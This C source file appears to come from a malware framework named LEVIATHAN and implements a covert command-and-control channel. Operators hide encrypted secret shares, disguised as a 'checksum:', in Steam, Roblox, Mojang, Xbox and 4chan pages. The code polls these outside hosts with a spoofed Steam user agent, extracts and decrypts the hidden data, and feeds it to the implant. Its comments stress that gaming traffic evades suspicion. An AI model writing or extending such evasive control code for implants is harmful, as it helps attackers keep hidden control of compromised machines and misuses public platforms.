/*
 * LEVIATHAN — GAMING PLATFORM C2 CHANNEL
 *
 * Uses gaming platforms as C2 dead drops.
 * Gaming traffic is extremely common, varied, and low-suspicion.
 *
 * Channels:
 *   - Steam: game workshop item descriptions (steamcommunity.com)
 *   - Roblox: game data store API (apis.roblox.com)
 *   - Minecraft: server MOTD + player list (query protocol)
 *   - Discord: rich presence activity state (not messages — activity!)
 *   - Xbox: profile bio text (profile.xboxlive.com)
 *
 * Steganographic method: profile/workshop description encoding
 *   The operator writes the SSS share as hex in a game workshop
 *   item description or profile bio, disguised as a "mod hash"
 *   or "version checksum."
 *
 * All clearnet HTTPS. No Tor. No suspicious traffic.
 */

#include "c2_puremath.h"
#include <ctype.h>

typedef struct {
    const wchar_t *host;
    const wchar_t *path;
} GamePlatform;

static const GamePlatform game_platforms[] = {
    { L"steamcommunity.com",
      L"/sharedfiles/filedetails/?id=ITEM_ID" },
    { L"apis.roblox.com",
      L"/datastores/v1/playDataStore/items/ITEM_ID" },
    { L"api.mojang.com",
      L"/user/profile/USERNAME" },
    { L"profile.xboxlive.com",
      L"/users/xuid(XUID)/profile/settings" },
    { L"boards.4chan.org",
      L"/v/thread/THREAD_ID" }  /* not gaming per se, but same traffic class */
};
#define GAME_COUNT (sizeof(game_platforms) / sizeof(game_platforms[0]))

/* ═══════ Hex Checksum Extraction ═══════ */

static u32 extract_hex_checksum(const u8 *data, u32 len, u8 *out, u32 out_max) {
    const char needle[] = "checksum:";
    u32 i = 0;
    u32 out_pos = 0;

    while (i + 9 < len) {
        if (tolower(data[i]) == 'c' && tolower(data[i+1]) == 'h' &&
            tolower(data[i+2]) == 'e' && tolower(data[i+3]) == 'c' &&
            tolower(data[i+4]) == 'k' && tolower(data[i+5]) == 's' &&
            tolower(data[i+6]) == 'u' && tolower(data[i+7]) == 'm' &&
            data[i+8] == ':') {
            i += 9;

            while (i < len && (data[i] == ' ' || data[i] == '\t')) i++;

            u8 hi = 0;
            int have_hi = 0;
            while (i < len && out_pos < out_max) {
                u8 c = data[i];
                if (c == '"' || c == '<' || c == ',' || c == '\n' || c == '\r') break;
                i++;

                u8 val;
                if (c >= '0' && c <= '9') val = c - '0';
                else if (c >= 'a' && c <= 'f') val = c - 'a' + 10;
                else if (c >= 'A' && c <= 'F') val = c - 'A' + 10;
                else continue;

                if (!have_hi) { hi = val; have_hi = 1; }
                else { out[out_pos++] = (hi << 4) | val; have_hi = 0; }
            }
            break;
        }
        i++;
    }

    return out_pos;
}

/* ═══════ Gaming Platform Fetch ═══════ */

void c2_gaming_fetch(void) {
    u32 plat_idx = (u32)(g_state.tick_count % GAME_COUNT);
    const GamePlatform *plat = &game_platforms[plat_idx];

    u8 response[C2_MAX_PAYLOAD];
    u32 resp_len = pm_http_get(plat->host, plat->path,
                               L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                               L"Valve/Steam HTTP Client",
                               response, sizeof(response));

    if (resp_len == 0) return;

    u8 raw_share[256];
    u32 share_len = extract_hex_checksum(response, resp_len,
                                         raw_share, sizeof(raw_share));

    if (share_len == 0) return;

    u8 ch_key[32];
    u8 kdf_input[33];
    memcpy(kdf_input, g_state.master_key, 32);
    kdf_input[32] = (u8)CH_GAMING;
    static const u8 game_id = (u8)CH_GAMING;
    pm_kdf(kdf_input, 33, (const u8*)"chkey", 5,
           &game_id, 1, ch_key, 32);

    u64 nonce = g_state.tick_count;
    pm_stream_xor(raw_share, share_len, ch_key, 32, nonce);

    c2_sss_process_share((u8)CH_GAMING, raw_share, share_len);

    memset(raw_share, 0, sizeof(raw_share));
    memset(ch_key, 0, sizeof(ch_key));
}
